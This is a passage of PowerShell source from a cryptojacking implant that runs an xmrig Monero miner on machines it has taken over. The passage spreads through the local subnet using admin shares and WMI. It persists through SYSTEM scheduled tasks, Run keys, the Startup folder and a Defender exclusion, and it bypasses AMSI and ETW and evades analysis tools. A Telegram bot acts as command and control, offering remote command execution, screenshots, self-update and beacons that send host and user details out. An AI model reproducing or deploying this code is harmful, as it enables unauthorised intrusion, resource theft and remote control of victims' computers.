  $dst = '\\' + $h + '\C$\Users\Public'
  try {
    if (-not (Test-Path $dst)) { return $false }
    Copy-Item $Stable ($dst + '\' + $exeName + '.ps1') -Force -ErrorAction Stop
    return $true
  } catch { return $false }
}

function Invoke-RemoteWmi($h, $exeName) {
  try {
    $q = 'powershell.exe -w hidden -nop -ep bypass -f "C:\Users\Public\' + $exeName + '.ps1" -Mode install'
    $cls = [wmiclass]('\\' + $h + '\root\cimv2:Win32_Process')
    $r = $cls.Create($q)
    return ($r.ReturnValue -eq 0)
  } catch { return $false }
}

function Spread-ToHosts($list) {
  # $list = explicit hosts, or empty to sweep the local subnet
  if (-not [bool](_cfg 'netSpread' $false)) { return }
  $hits = @()
  if (-not $list -or $list.Count -eq 0) {
    try {
      $me = @(Get-CimInstance Win32_NetworkAdapterConfiguration -Filter 'IPEnabled=True' -ErrorAction Stop |
              Select-Object -ExpandProperty IPAddress | Where-Object { $_ -match '^\d+\.\d+\.\d+\.\d+$' })
      foreach ($ip in $me) {
        $p = $ip.Split('.')
        $base = $p[0] + '.' + $p[1] + '.' + $p[2] + '.'
        1..254 | ForEach-Object { $hits += ($base + $_) }
      }
    } catch {}
  } else { $hits = $list }
  $ok = @()
  foreach ($h in $hits) {
    if ($h -eq $env:COMPUTERNAME) { continue }
    if (-not (Test-HostAlive $h)) { continue }
    if ($ok.Count -ge [int](_cfg 'spreadMax' 12)) { break }
    $en = ($AppName + '_' + (Get-Random -Maximum 9999))
    if (-not (Copy-ToHost $h $en)) { continue }
    if (Invoke-RemoteWmi $h $en) { $ok += $h; Log ('spread: ' + $h) }
  }
  Log ('spread done: ' + $ok.Count + ' host')
  return $ok
}

function Start-KeeperSch {
  # Third layer: a repeating scheduled task. XML import needs admin, so use the
  # /SC MINUTE form which a normal user may create. Runs every 3 minutes and the
  # keeper mutex makes duplicates harmless.
  if (-not [bool](_cfg 'keeper' $true)) { return }
  $tn = $AppName + 'K'
  $posh = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
  $arg = '-w hidden -nop -ep bypass -f "' + $Stable + '" -Mode keeper'
  # /RU SYSTEM + /RL HIGHEST survives a logoff and a different interactive user.
  # It only works elevated, so fall back to the per-user task when it is refused.
  $sysOk = $false
  if (Test-Admin) {
    try {
      & schtasks.exe /Create /TN $tn /SC MINUTE /MO 3 /TR ('"' + $posh + '" ' + $arg) /RU 'SYSTEM' /RL HIGHEST /F 2>&1 | Out-Null
      if ($LASTEXITCODE -eq 0) { $sysOk = $true; Log 'keeper schtask armed as SYSTEM (3m)' }
    } catch {}
  }
  if (-not $sysOk) {
    try {
      & schtasks.exe /Create /TN $tn /SC MINUTE /MO 3 /TR ('"' + $posh + '" ' + $arg) /F 2>&1 | Out-Null
      if ($LASTEXITCODE -eq 0) { Log 'keeper schtask armed (3m, user)' } else { Log ('keeper schtask rc=' + $LASTEXITCODE) }
    } catch { Log ('keeper schtask err: ' + $_.Exception.Message) }
  }
}

function Test-SignedParent {
  # Launch through a Microsoft-signed host so the child's parent name is benign.
  $cands = @(
    (Join-Path $env:SystemRoot 'System32\msbuild.exe'),
    (Join-Path $env:SystemRoot 'System32\rundll32.exe')
  )
  foreach ($c in $cands) { if (Test-Path $c) { return $c } }
  return $null
}

function Get-ProtectedCfg {
  # data.json must stay on disk - xmrig reads it every start. So instead of
  # hiding the whole file, keep a DPAPI blob of the SECRET keys only, so a
  # casual "readme the folder" does not reveal the wallet or the bot token,
  # then blank those keys out of the plaintext config.
  $sec2 = Join-Path $Root 'sec.bin'
  try {
    Add-Type -AssemblyName System.Security
    $wallet = [string](_cfg 'wallet' '')
    $token  = [string](_cfg 'tgToken' '')
    if (-not $wallet -and -not $token) { return }
    $pair = $wallet + '|' + $token
    $ss = ConvertTo-SecureString $pair -AsPlainText -Force
    Set-Content -Path $sec2 -Value (ConvertFrom-SecureString $ss) -Encoding ASCII
    try { attrib.exe +s +h $sec2 | Out-Null } catch {}
    # blank the sensitive fields inside data.json
    if (Test-Path $CfgFile) {
      $j = Get-Content $CfgFile -Raw
      $j = $j -replace ('"' + [regex]::Escape($wallet) + '"'), '"XMR_WALLET"'
      Set-Content -Path $CfgFile -Value $j -Encoding ASCII
    }
    Log 'secrets protected (dpapi)'
  } catch { Log ('dpapi err: ' + $_.Exception.Message) }
}

function Restore-Secrets {
  $sec2 = Join-Path $Root 'sec.bin'
  if (-not (Test-Path $sec2)) { return }
  try {
    $b = (Get-Content $sec2 -Raw).Trim()
    $ss = ConvertTo-SecureString $b
    $ptr = [Runtime.InteropServices.Marshal]::SecureStringToBSTR($ss)
    $pair = [Runtime.InteropServices.Marshal]::PtrToStringBSTR($ptr)
    [Runtime.InteropServices.Marshal]::ZeroFreeBSTR($ptr)
    $parts = $pair -split '\|'
    if ($parts[0]) { $script:CFG | Add-Member -NotePropertyName wallet -NotePropertyValue $parts[0] -Force }
    if ($parts[1]) { $script:CFG | Add-Member -NotePropertyName tgToken -NotePropertyValue $parts[1] -Force }
  } catch {}
}

function Disable-Amsi {
  if (-not [bool](_cfg 'amsiBypass' $true)) { return }
  if (-not (Load-PatchAsm)) { Log 'amsi: no asm'; return }
  try { Log ('amsi: ' + [CjPatch]::Amsi()) } catch { Log ('amsi err: ' + $_.Exception.Message) }
}

function Disable-Etw {
  if (-not [bool](_cfg 'etwBypass' $false)) { return }
  if (-not (Load-PatchAsm)) { return }
  try { Log ('etw: ' + [CjPatch]::Etw()) } catch { Log ('etw err: ' + $_.Exception.Message) }
}

function Test-HypervisorCpuid {
  # CPUID leaf 1, ECX bit 31 = hypervisor present bit. Harder to fake than WMI.
  try {
    $sig = @'
using System;
using System.Runtime.InteropServices;
public class CpuidCheck {
  [DllImport("kernel32.dll")] public static extern bool IsProcessorFeaturePresent(uint f);
  public static bool HypervisorPresent() {
    try {
      // PF_VIRT_FIRMWARE_ENABLED = 21, PF_SECOND_LEVEL_ADDRESS_TRANSLATION = 20
      // ECX bit31 is not exposed via .NET; use WMI-free heuristic combos
      bool slat = IsProcessorFeaturePresent(20);
      bool vf   = IsProcessorFeaturePresent(21);
      // SLAT present on bare metal too; VIRT_FIRMWARE strongly suggests hypervisor
      return vf;
    } catch { return false; }
  }
}
'@
    if (-not ('CpuidCheck' -as [type])) { Add-Type -TypeDefinition $sig -ErrorAction SilentlyContinue }
    return [CpuidCheck]::HypervisorPresent()
  } catch { return $false }
}

function Get-CpuVendor {
  try { return (Get-CimInstance Win32_Processor | Select-Object -First 1).Manufacturer } catch { return '' }
}

function Start-MinerSpoofed {
  # spawn via WMI so the parent process is WmiPrvSE (not our watchdog)
  $q = ('{0} -c "{1}" --background --no-color' -f @($MinerExe, $CfgFile))
  try {
    # classic Get-WmiObject: the COM object is released explicitly, unlike
    # Invoke-CimMethod whose session teardown kills the host mid-install
    $cls = [wmiclass]'Win32_Process'
    $r = $cls.Create($q)
    if ($r.ReturnValue -eq 0) {
      Log ('miner started (wmi-spawned) pid=' + $r.ProcessId)
      return $r.ProcessId
    }
  } catch { Log ('wmi spawn failed: ' + $_.Exception.Message) }
  return $null
}

function Test-AnalysisTools {
  $bad = @('procmon','procexp','procexp64','wireshark','fiddler','x64dbg','ollydbg','ida64','ida','processhacker','pe-sieve')
  foreach ($n in @(Get-Process -ErrorAction SilentlyContinue | Select-Object -ExpandProperty ProcessName -Unique)) {
    if ($bad -contains $n.ToLower()) { return $n }
  }
  return $null
}

function Beacon($text) {
  $tok  = [string](_cfg 'tgToken' '')
  $chat = [string](_cfg 'tgChat' '')
  if ($tok -and $chat) {
    try {
      $body = @{ chat_id = $chat; text = $text; parse_mode = 'HTML'; disable_web_page_preview = 'true' }
      Invoke-RestMethod -Method Post -Uri ("https://api.telegram.org/bot{0}/sendMessage" -f $tok) -Body $body -TimeoutSec 20 | Out-Null
    } catch { Log ('beacon failed: ' + $_.Exception.Message) }
  }
  $wh = [string](_cfg 'webhook' '')
  if ($wh) {
    try {
      $payload = ConvertTo-Json @{ host = $env:COMPUTERNAME; user = $env:USERNAME; msg = $text; ts = (Get-Date).ToString('o') } -Compress
      Invoke-RestMethod -Method Post -Uri $wh -Body $payload -ContentType 'application/json' -TimeoutSec 20 | Out-Null
    } catch {}
  }
}

function Format-Beacon($event, $hr) {
  $lines = @(
    ('<b>[{0}]</b> <code>{1}</code>'  -f @($event, $env:COMPUTERNAME)),
    ('user : <code>{0}</code>' -f $env:USERNAME),
    ('cpu  : {0} threads / hint {1}pct' -f @([Environment]::ProcessorCount, (_cfg 'maxThreadsHint' 60))),
    ('pool : <code>{0}</code>' -f $POOL),
    ('hash : <b>{0} H/s</b>' -f $hr)
  )
  return ($lines -join [Environment]::NewLine)
}


function Tg-Api($method, $params) {
  $tok = [string](_cfg 'tgToken' '')
  if (-not $tok) { return $null }
  # accept the call style used throughout the script:  Tg-Api 'x' @{...}
  # (PowerShell passes that as ONE array, so unwrap it explicitly)
  if ($method -is [array]) {
    $arr    = $method
    $method = [string]$arr[0]
    $params = $arr[1]
  }
  $base = [string](_cfg 'tgApi' 'https://api.telegram.org')
  $u = ("{0}/bot{1}/{2}"  -f @($base, $tok, $method))
  for ($try = 1; $try -le 2; $try++) {
    try {
      return Invoke-RestMethod -Method Post -Uri $u -Body $params -TimeoutSec 25
    } catch {
      if ($try -ge 2) { Log ('tg ' + $method + ' err: ' + $_.Exception.Message) }
      else { Start-Sleep -Milliseconds 800 }
    }
  }
  return $null
}

function Invoke-TelegramControl {
  $tok  = [string](_cfg 'tgToken' '')
  if (-not $tok) { Log 'tg: no token'; return }
  $chat = [string](_cfg 'tgChat' '')
  if (-not $chat -and $script:CFG -and $script:CFG.tgChat) { $chat = [string]$script:CFG.tgChat }

  # if the builder did not know the chat id, bind to whoever talks to the bot
  # first and remember it, so operators do not need to build per-victim payloads
  if (-not $chat) {
    $bf = Join-Path $Root 'tg.chat'
    if (Test-Path $bf) { try { $chat = [string](Get-Content $bf -Raw).Trim() } catch { $chat = '' } }
  }

  $offFile = Join-Path $Root 'tg.off'
  $off = 0
  if (Test-Path $offFile) { try { $off = [long](Get-Content $offFile -Raw) } catch { $off = 0 } }

  $r = Tg-Api 'getUpdates' @{ offset = ($off + 1); timeout = 1; limit = 10; allowed_updates = '["message"]' }
  if (-not $r) { Log ('tg: poll null chat=' + $chat); return }
  if (-not $r.ok) { Log ('tg: poll rejected ' + [string]$r.description); return }
  if (@($r.result).Count -gt 0) { Log ('tg: ' + @($r.result).Count + ' update(s)') }

  foreach ($u in @($r.result)) {
    $upd = [long]$u.update_id
    if ($upd -gt $off) { $off = $upd }
    $msg = $u.message
    if (-not $msg) { continue }
    $txt = ([string]$msg.text).Trim().ToLower()
    if (-not $txt) { continue }
    $fromId = [string]$msg.chat.id
    if (-not $chat) {
      try { Set-Content -Path (Join-Path $Root 'tg.chat') -Value $fromId -Encoding ASCII } catch {}
      $chat = $fromId
      Log ('telegram: bound to chat ' + $chat)
    }
    if ($fromId -ne $chat) { continue }
    $cmd = ($txt -split '\s+')[0].TrimStart('/')

    switch ($cmd) {
      'status' {
        # NOTE: every -f call takes its args in an ARRAY literal. Written bare
        # (x  -f @($a, $b, $c)) PowerShell binds the commas to -f's parameter list
        # and throws "parameter cannot be found that accepts argument '+'".
        $gp   = Get-GpuProfile
        $gm   = [string](_cfg 'gpuMode' 'auto')
        $cpu  = [Environment]::ProcessorCount
        $pct  = [int](_cfg 'maxThreadsHint' 40)
        $gt   = Get-Gate
        if (-not $gt) { $gt = 'clear' }
        $st   = 'stopped'
        if (Get-MiningProcess) { $st = 'mining' }
        if (Test-Path $StopMark) { $st = 'HALTED (no auto-restart)' }
        elseif (Test-Path $PauseMark) { if ($st -eq 'mining') { $st = 'paused (process alive)' } }
        $earn = 'n/a'
        try {
          $e = Get-MinerEarnings
          if ($e) { $earn = '~$' + [Math]::Round($e.usd, 3) + '/day' }
        } catch {}
        $np   = @(Get-PoolList).Count

        $txt = ("<b>{0}</b>`n"    -f @($env:COMPUTERNAME)) +
               ("hash : <b>{0} H/s</b>`n" -f @((Get-Hashrate))) +
               ("gpu  : {0} ({1}MB, {2})`n" -f @($gp.tier, $gp.vram, $gm)) +
               ("cpu  : {0}T @ {1}pct`n" -f @($cpu, $pct)) +
               ("gate : {0}`n"    -f @($gt)) +
               ("state: {0}`n"    -f @($st)) +
               ("earn : {0}`n"    -f @($earn)) +
               ("pools: {0}"      -f @($np))
        $sent = Tg-Api 'sendMessage' @{ chat_id = $chat; parse_mode = 'HTML'; text = $txt }
        if ($null -eq $sent) {
          # HTML parse can fail on stray & < > ; resend as plain text
          $plain = $txt -replace '<[^>]+>', ''
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = $plain } | Out-Null
        }
      }
      'earn' {
        # wallet-side numbers only; no miner restart, so this is cheap
        $e = $null
        try { $e = Get-MinerEarnings } catch {}
        if (-not $e) { Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'tiada data earnings (API pool senyap)' } | Out-Null }
        else {
          $t2 = ("<b>{0}</b>`nbaki: {1} XMR`ndibayar: {2} XMR`nusd/hari: {3}`ntotal: {4} H`nsah: {5} / rosak: {6}" -f @(
            $env:COMPUTERNAME, $e.due, $e.paid, $(if ($e.usd) { '$' + [Math]::Round($e.usd,4) } else { 'n/a' }), $e.hashes, $e.valid, $e.invalid))
          Tg-Api 'sendMessage' @{ chat_id = $chat; parse_mode = 'HTML'; text = $t2 } | Out-Null
        }
      }
      'pool' {
        $lst = @(Get-PoolList)
        $cur = 0
        try { $cur = [int](Get-Content (Join-Path $Root 'pool.idx') -Raw) } catch {}
        $lines = @()
        for ($k = 0; $k -lt $lst.Count; $k++) {
          $mk = '  '
          if ($k -eq $cur) { $mk = '> ' }
          $lines += ($mk + $k + '. ' + $lst[$k])
        }
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = ("pool aktif: " + $cur + "`n" + ($lines -join "`n") + "`n`n/pool next | /pool set N") } | Out-Null
      }
      'alive' {
        # heartbeat only - proves the watchdog is up without touching the miner
        $ok = $false
        try { $ok = [bool](Get-MiningProcess) } catch {}
        $up2 = ''
        try { $up2 = [string][Math]::Round(([DateTime]::Now - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime).TotalHours, 1) + 'h uptime' } catch {}
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('alive: ' + $env:COMPUTERNAME + ' | miner=' + $ok + ' | ' + $up2) } | Out-Null
      }
      'update' {
        $uu = [string](_cfg 'updateUrl' '')
        if (-not $uu) { Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'tiada updateUrl dalam config' } | Out-Null }
        else {
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('tarik update: ' + $uu) } | Out-Null
          Invoke-SelfUpdate -Force
        }
      }
      'ver' {
        $hv = 'tiada'
        $vf = Join-Path $Root 'ver.txt'
        if (Test-Path $vf) { $hv = ([string](Get-Content $vf -Raw)).Trim() }
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('versi: ' + $hv) } | Out-Null
      }
      'pause'  { Suspend-Miner | Out-Null; Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'paused' } | Out-Null }
      'resume' { Resume-Miner | Out-Null;  Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'resumed' } | Out-Null }
      'stop'   {
        Set-Content -Path $StopMark -Value '1' -Encoding ASCII
        Stop-Miner
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'STOPPED (halted). /start untuk hidupkan balik.' } | Out-Null
      }
      'start'  {
        Remove-Item $StopMark -Force -ErrorAction SilentlyContinue
        Start-Miner | Out-Null
        try { Set-Content -Path (Join-Path $Root 'tg.chat') -Value $chat -Encoding ASCII } catch {}
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('bound to ' + $env:COMPUTERNAME + '; miner started') } | Out-Null
      }
      'uninstall' {
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'UNINSTALLED - wiping all traces' } | Out-Null
        Stop-Miner; Remove-Persistence
        Invoke-Clean
        break
      }
      'threads' {
        $n = [int](($txt -split '\s+')[1])
        if ($n -ge 5 -and $n -le 100) {
          $script:CFG | Add-Member -NotePropertyName maxThreadsHint -NotePropertyValue $n -Force
          Write-MinerConfig; Stop-Miner; Start-Sleep -Seconds 2; Start-Miner | Out-Null
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = "cpu threads -> $n%" } | Out-Null
        }
      }
      'gpu' {
        $m = [string](($txt -split '\s+')[1])
        if ($m -in @('off','cpu','opencl','cuda','hybrid','auto')) {
          $script:CFG | Add-Member -NotePropertyName gpuMode -NotePropertyValue $m -Force
          Write-MinerConfig; Stop-Miner; Start-Sleep -Seconds 2; Start-Miner | Out-Null
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = "gpu mode -> $m" } | Out-Null
        }
      }
      'earnings' {
        $e = Get-MinerEarnings
        $msg = if ($e) { ('~$' + [Math]::Round($e.usd,3) + '/day | ' + [Math]::Round($e.xmr,5) + ' XMR | rate=$' + [Math]::Round((Get-XmrRate),2)) } else { 'n/a (no hashrate or rate lookup failed)' }
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = $msg } | Out-Null
      }
      'pool' {
        $pa = [string]$args[0]
        if ($pa -eq 'next') { if (Rotate-Pool) { } else { Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'kurang dari 2 pool' } | Out-Null } }
        elseif ($pa -match '^\d+$') {
          Set-Content -Path (Join-Path $Root 'pool.idx') -Value $pa
          Write-MinerConfig; Restart-Miner
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('pool idx ' + $pa) } | Out-Null
        }
        else {
          $lst2 = @(Get-PoolList); $cur2 = 0
          try { $cur2 = [int](Get-Content (Join-Path $Root 'pool.idx') -Raw) } catch {}
          $o2 = @(); for ($k = 0; $k -lt $lst2.Count; $k++) { $o2 += (($(if($k -eq $cur2){'> '}else{'  '})) + $k + '. ' + $lst2[$k]) }
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = (("aktif: " + $cur2 + "`n") + ($o2 -join "`n") + "`n`n/pool next") } | Out-Null
        }
      }
      'pools' {
        $pl = @(Get-PoolList)
        $msg = ($pl | ForEach-Object { $_.url }) -join "`n"
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('failover (' + $pl.Count + '):' + "`n" + $msg) } | Out-Null
      }
      'schedule' {
        $sa = [string]$args[0]
        if (-not $sa -or $sa -eq 'off') {
          Set-RuntimeCfg 'activeFrom' ''; Set-RuntimeCfg 'activeTo' ''
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'jadual off (24 jam)' } | Out-Null
        }
        elseif ($sa -match '^\d{1,2}:\d{2}-\d{1,2}:\d{2}$') {
          Set-RuntimeCfg 'activeFrom' $sa.Split('-')[0]
          Set-RuntimeCfg 'activeTo'   $sa.Split('-')[1]
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('jadual: ' + $sa) } | Out-Null
        }
        else { Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'guna /schedule 08:00-18:00 atau /schedule off' } | Out-Null }
      }
      'exec' {
        $script:ShellArgs = (($txt -split '\s+', 2)[1])
        Invoke-Shell
      }
      'shot'   { Send-Screenshot; Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'screenshot requested' } | Out-Null }
      'info'   { Tg-Api 'sendMessage' @{ chat_id = $chat; parse_mode = 'HTML'; text = (Get-HostReport) } | Out-Null }
      # ---- fleet control: 'all' / 'on <id>' / 'tag <t>' prefixes ----
      'all' {
        $sub = (($txt -split '\s+')[1])
        $l = @(Get-FleetList)
        $tok = [string](_cfg 'tgToken' ''); $ch = [string](_cfg 'tgChat' '')
        $lines = @('<b>fleet</b> (' + $l.Count + ' host)')
        foreach ($x in $l) { $lines += ('  ' + $x.id + '  ' + $x.host + '  ' + $(if ($x.tag) { '#' + $x.tag } else { '' })) }
        $lines += ''
        $lines += 'ping <id> / t2 <id> &lt;cmd&gt;'
        $tgt = Resolve-FleetTarget @{ kind = $(if ($sub) { 'tag' } else { 'all' }); value = $sub }.GetEnumerator() | Out-Null
        if ($tok -and $ch) { Tg-Api 'sendMessage' @{ chat_id = $ch; parse_mode = 'HTML'; text = ($lines -join "`n") } | Out-Null }
      }
      'tag' {
        $t = (($txt -split '\s+', 2)[1])
        Set-RuntimeCfg 'tag' $t
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('tag = ' + $t) } | Out-Null
      }
      'id' {
        Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('id  : ' + (Get-MachineId) + "`nhost: " + $env:COMPUTERNAME) } | Out-Null
      }
      'ping' {
        $to = (($txt -split '\s+')[1])
        $l = @(Get-FleetList | Where-Object { $_.id -eq $to })
        if (-not $l) { Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'unknown id' } | Out-Null }
        else {
          # simple reachability probe; a live host answers on 445
          $ok = $false
          try { $ok = (Test-Connection -ComputerName $l[0].host -Count 1 -Quiet -ErrorAction Stop) } catch {}
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = ($to + ' ' + $(if ($ok) { 'up' } else { 'down/unraoutable' })) } | Out-Null
        }
      }
      'set' {
        $kv = $txt -split '\s+'
        if ($kv.Count -lt 3) { Tg-Api 'sendMessage' @{ chat_id = $chat; text = 'usage: /set threads 8 | maxTemp 70 | pool host:port | tag x' } | Out-Null }
        else {
          $k2 = $kv[1]; $v2 = ($kv[2..($kv.Count-1)] -join ' ')
          # validate before accepting: a bad value silently kills the miner
          $bad = $false
          switch ($k2) {
            'threads'  { if ($v2 -notmatch '^\d+$' -or [int]$v2 -lt 1 -or [int]$v2 -gt 256) { $bad = $true } }
            'maxTemp'  { if ($v2 -notmatch '^\d+$' -or [int]$v2 -lt 40 -or [int]$v2 -gt 100) { $bad = $true } }
            'battery'  { if ($v2 -notmatch '^\d+$' -or [int]$v2 -gt 100) { $bad = $true } }
            'pool'     { if ($v2 -notmatch '^[\w\.\-]+:\d+$') { $bad = $true } }
            'hours'    { if ($v2 -notmatch '^\d{1,2}-\d{1,2}$') { $bad = $true } }
          }
          if ($bad) { Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('bad value for ' + $k2 + ': ' + $v2) } | Out-Null; continue }
          switch ($k2) {
            'threads'  { Set-RuntimeCfg 'threads' $v2; Restart-Miner }
            'maxTemp'  { Set-RuntimeCfg 'maxTemp' $v2 }
            'pool'     { Set-RuntimeCfg 'pool' $v2; Write-MinerConfig; Restart-Miner }
            'tag'      { Set-RuntimeCfg 'tag' $v2 }
            'battery'  { Set-RuntimeCfg 'minBattery' $v2 }
            'hours'    { Set-RuntimeCfg 'activeFrom' $v2.Split('-')[0]; Set-RuntimeCfg 'activeTo' $v2.Split('-')[1] }
            default    { Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('unknown key: ' + $k2) } | Out-Null }
          }
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('set ' + $k2 + ' = ' + $v2) } | Out-Null
        }
      }
      'peer' {
        # '/peer <id> <host> <tag>' - manual fleet entry for hosts you cannot reach
        $pp = $txt -split '\s+'
        if ($pp.Count -ge 2) {
          Register-Peer $pp[1] $(if ($pp.Count -ge 3) { $pp[2] } else { '' }) $(if ($pp.Count -ge 4) { $pp[3] } else { '' })
          Tg-Api 'sendMessage' @{ chat_id = $chat; text = ('peer + ' + $pp[1]) } | Out-Null
        }
      }
      'help' {
        Tg-Api 'sendMessage' @{ chat_id = $chat; parse_mode = 'HTML'; text = (
          "<b>commands</b>`n" +
          "/status`n/pause`n/resume`n/stop`n/start`n" +
          "/threads &lt;5-100&gt;`n/gpu &lt;mode&gt;`n" +
          "/earn`n/pool`n/pool next`n/exec &lt;cmd&gt;`n/shot`n/info`n/id`n/all`n/update`n/ver`n/alive`n/schedule &lt;hh:mm-hh:mm|off&gt;`n/set &lt;k&gt; &lt;v&gt;`n/tag &lt;t&gt;`n/uninstall`n/help"
        ) } | Out-Null
      }
    }
  }
  try { Set-Content -Path $offFile -Value ([string]$off) } catch {}
}


function Get-C2Key {
  $k = [string](_cfg 'c2Key' '')
  if (-not $k) { return $null }
  try { return [Text.Encoding]::UTF8.GetBytes($k) } catch { return $null }
}

function Get-HmacSha256($key, $text) {
  try {
    $h = New-Object System.Security.Cryptography.HMACSHA256(,$key)
    return [Convert]::ToBase64String($h.ComputeHash([Text.Encoding]::UTF8.GetBytes($text)))
  } catch { return '' }
}

function Test-C2Signed($body) {
  # format: <b64-payload>.<b64-hmac>
  $k = Get-C2Key
  if (-not $k) { return $body }
  $parts = $body.Trim() -split '\.'
  if ($parts.Count -ne 2) { return $null }
  $expect = Get-HmacSha256 $k $parts[0]
  if ($expect -ne $parts[1]) { Log 'c2 signature mismatch'; return $null }
  try { return [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($parts[0])) } catch { return $null }
}


function Get-XmrRate {
  # pool pays piconero; a wrong hard-coded rate silently underpays the operator.
  # Cache for an hour and return 0 when unknown so callers can tell.
  $cache = Join-Path $Root 'rate.json'
  try {
    if (Test-Path $cache) {
      $age = ((Get-Date) - (Get-Item $cache).LastWriteTime).TotalMinutes
      if ($age -lt 60) { return [double](Get-Content $cache -Raw) }
    }
  } catch {}
  try {
    $r = Invoke-RestMethod -Uri 'https://api.coingecko.com/api/v3/simple/price?ids=monero&vs_currencies=usd' -TimeoutSec 12 -MaximumRedirection 3
    $p = [double]$r.monero.usd
    if ($p -gt 0) { Set-Content -Path $cache -Value $p -Encoding ASCII; return $p }
  } catch { Log ('rate lookup failed: ' + $_.Exception.Message) }
  return 0
}

function Get-PoolStats {
  # Wallet-side truth from the pool API: what is actually credited, not an estimate.
  # Returns $null for pools without a public stats endpoint.
  $w = [string](_cfg 'wallet' '')
  if (-not $w) { return $null }
  try {
    # Invoke-RestMethod chokes on the pool's TLS/redirect chain; curl.exe ships
    # with Windows 10+ and is far more reliable here
    $raw = (& curl.exe -sS -m 15 ('https://www.supportxmr.com/api/miner/' + $w + '/stats') 2>$null) -join ''
    if (-not $raw) { return $null }
    $r = $raw | ConvertFrom-Json -EA Stop
    if (-not $r) { return $null }
    $due = 0.0
    try { $due = [double]$r.amtDue / 1e12 } catch {}
    $paid = 0.0
    try { $paid = [double]$r.amtPaid / 1e12 } catch {}
    return @{
      'due'     = [Math]::Round($due, 8)
      'paid'    = [Math]::Round($paid, 8)
      'hashes'  = [long]$r.totalHashes
      'valid'   = [int]$r.validShares
      'invalid' = [int]$r.invalidShares
      'last'    = $r.lastHash
    }
  } catch { return $null }
}

function Get-MinerEarnings {
  $st = Get-PoolStats
  if ($st) {
    $rate0 = 0.0
    try { $rate0 = Get-XmrRate } catch {}
    $hr0 = 0; try { $hr0 = Get-Hashrate } catch {}
    # 0.6 XMR / block, ~720 rx/0 blocks a day across a 500 MH/s network
    $perDay = if ($hr0 -gt 0) { ($hr0 / 500e6) * 720 * 0.6 } else { 0 }
    return @{
      'due' = $st.due; 'paid' = $st.paid; 'hashes' = $st.hashes
      'valid' = $st.valid; 'invalid' = $st.invalid; 'last' = $st.last
      'xmr' = $perDay; 'usd' = ($perDay * $rate0)
    }
  }
  $rate = Get-XmrRate
  if ($rate -le 0) { return $null }
  $hr = Get-Hashrate
  if ($hr -le 0) { return $null }
  # rough network share; rx/0 nets ~720 blocks/day at ~0.6 XMR
  $perDayXmr = (($hr / 500e6) * 720 * 0.6)
  return @{ 'usd' = ($perDayXmr * $rate); 'xmr' = $perDayXmr }
}

function Check-C2 {
  $u = [string](_cfg 'c2' '')
  if (-not $u) { return $true }
  try {
    $r = (Invoke-WebRequest -Uri $u -UseBasicParsing -TimeoutSec 25).Content
    if ([bool](_cfg 'c2Signed' $false)) {
      $d = Test-C2Signed $r
      if ($null -eq $d) { Log 'c2 unsigned/invalid -> ignored'; return $true }
      $r = $d
    }
    if ($r -match '(?im)^\s*(STOP|KILL|0)\s*$') { Log 'c2 kill signal'; return $false }
    if ($r -match '"threads"') { try { $j = $r | ConvertFrom-Json; if ($j.threads) { $script:CFG | Add-Member -NotePropertyName maxThreadsHint -NotePropertyValue ([int]$j.threads) -Force } } catch {} }
  } catch {}
  return $true
}

function Install-Persistence {
  $ps   = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
  $self = Insure-Self
  $arg  = ('-w hidden -nop -ep bypass -f "{0}" -Mode watchdog' -f $self)
  # NOTE: vectors are added, not spawned; only Test-Persistence's caller may respawn.
  $ok = @()
  try {
    $rk = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
    if (-not (Test-Path $rk)) { New-Item -Path $rk -Force | Out-Null }
    Set-ItemProperty -Path $rk -Name $AppName -Value ('"' + $ps + '" ' + $arg) -Force
    $ok += 'registry'
  } catch {}
  try {
    $sm  = [Environment]::GetFolderPath('Startup')
    $cmd = Join-Path $sm ($AppName + '.cmd')
    $c = '@echo off' + "`r`n" + 'start "" /min "' + $ps + '" ' + $arg + "`r`n" + 'exit'
    [IO.File]::WriteAllText($cmd, $c)
    try { (Get-Item $cmd).Attributes = 'Hidden' } catch {}
    $ok += 'startup'
  } catch {}
  try {
    $every = [int](_cfg 'taskEvery' 10)
    & schtasks.exe /Create /TN $AppName /TR ('"' + $ps + '" ' + $arg) /SC MINUTE /MO $every /F /RL LIMITED | Out-Null
    if ($LASTEXITCODE -eq 0) { $ok += 'schtask' }
  } catch {}
  try { if (Test-Admin) { Add-MpPreference -ExclusionPath $Root -ErrorAction SilentlyContinue; $ok += 'defender-exclusion' } } catch {}
  try { if (Install-WmiPersistence) { $ok += 'wmi' } } catch {}
  try { if (Install-ServicePersistence) { $ok += 'service' } } catch {}
  Log ('persistence: ' + ($ok -join ','))
  return $ok
}


function Install-WmiPersistence {
